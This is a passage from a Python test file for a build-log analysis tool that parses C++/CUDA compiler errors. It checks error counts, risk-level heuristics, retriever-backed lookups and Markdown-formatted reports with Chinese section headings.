        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1

    def test_nvcc_error_with_cuda_heuristic(self):
        log = "src/fft.cu:88:10: error: cudaError_t error was not handled\n"
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert len(result["entries"][0]["suggestions"]) >= 1

    def test_multiple_errors_all_analyzed(self):
        log = (
            "src/a.cu:10:3: error: 'x' was not declared in this scope\n"
            "src/b.cpp:20:5: error: expected ';' before 'return'\n"
            "undefined reference to `some_function'\n"
        )
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 3

    def test_analyze_with_retriever_populated(self):
        """When a retriever is available, related_code should be searched."""
        log = "src/test.cu:15:3: error: 'undefined_var' was not declared in this scope\n"

        # Build a context with retriever that has indexed code
        provider = MockEmbeddingProvider(dimension=32)
        store = InMemoryVectorStore()
        retriever = Retriever(provider=provider, store=store)

        from tests.test_qa import _make_chunk
        chunks = [
            _make_chunk(1, "test_func", "void test_func() { int x = 0; }",
                       file_path="src/test.cu", tags=["CUDA"]),
        ]
        texts = [c["content"] for c in chunks]
        embeddings = provider.embed_batch(texts)
        store.add(chunks, embeddings)

        ctx = ToolContext(retriever=retriever)
        result = execute_tool("analyze_build", {"build_log": log}, ctx)
        assert result["error_count"] >= 1
        # related_code may or may not match (mock embeddings are random),
        # but the analysis should not crash
        assert "error" not in result or result["error"] is None


class TestAnalyzeWithContext:
    """Tests for analyze_with_context function directly."""

    def test_returns_error_analysis_result(self):
        from src.tools.analyze_error import analyze_with_context
        log = "src/main.cu:120:5: error: expected ';' before 'return'\n"
        result = analyze_with_context(log)
        assert result.error_count >= 1
        assert result.summary

    def test_format_analysis_produces_markdown(self):
        from src.tools.analyze_error import analyze_with_context, format_analysis
        log = "src/main.cu:120:5: error: expected ';' before 'return'\n"
        result = analyze_with_context(log)
        formatted = format_analysis(result)
        assert "## 编译错误分析" in formatted
        assert "可能原因" in formatted
        assert "建议修改方式" in formatted

    def test_specific_heuristics(self):
        """Test each category of error heuristic."""
        from src.tools.analyze_error import analyze_with_context

        test_cases = [
            ("src/a.cu:1:1: error: expected ';' at end of declaration\n", "low"),
            ("src/a.cu:1:1: error: 'foo' was not declared in this scope\n", "medium"),
            ("undefined reference to `bar'\n", "high"),
            ("cannot find -lcufft\n", "high"),
            ("src/a.cu:1:1: error: no matching function for call to 'foo'\n", "medium"),
            ("Segmentation fault (core dumped)\n", "high"),
            ("src/a.cu:1:1: error: CUDA kernel launch failed\n", "high"),
        ]

        for log, expected_risk in test_cases:
            result = analyze_with_context(log)
            assert result.error_count >= 1, f"Should parse: {log[:40]}"
            # Risk level is set
            assert result.entries[0].risk_level == expected_risk, \
                f"Risk mismatch for {log[:40]}: got {result.entries[0].risk_level}, expected {expected_risk}"
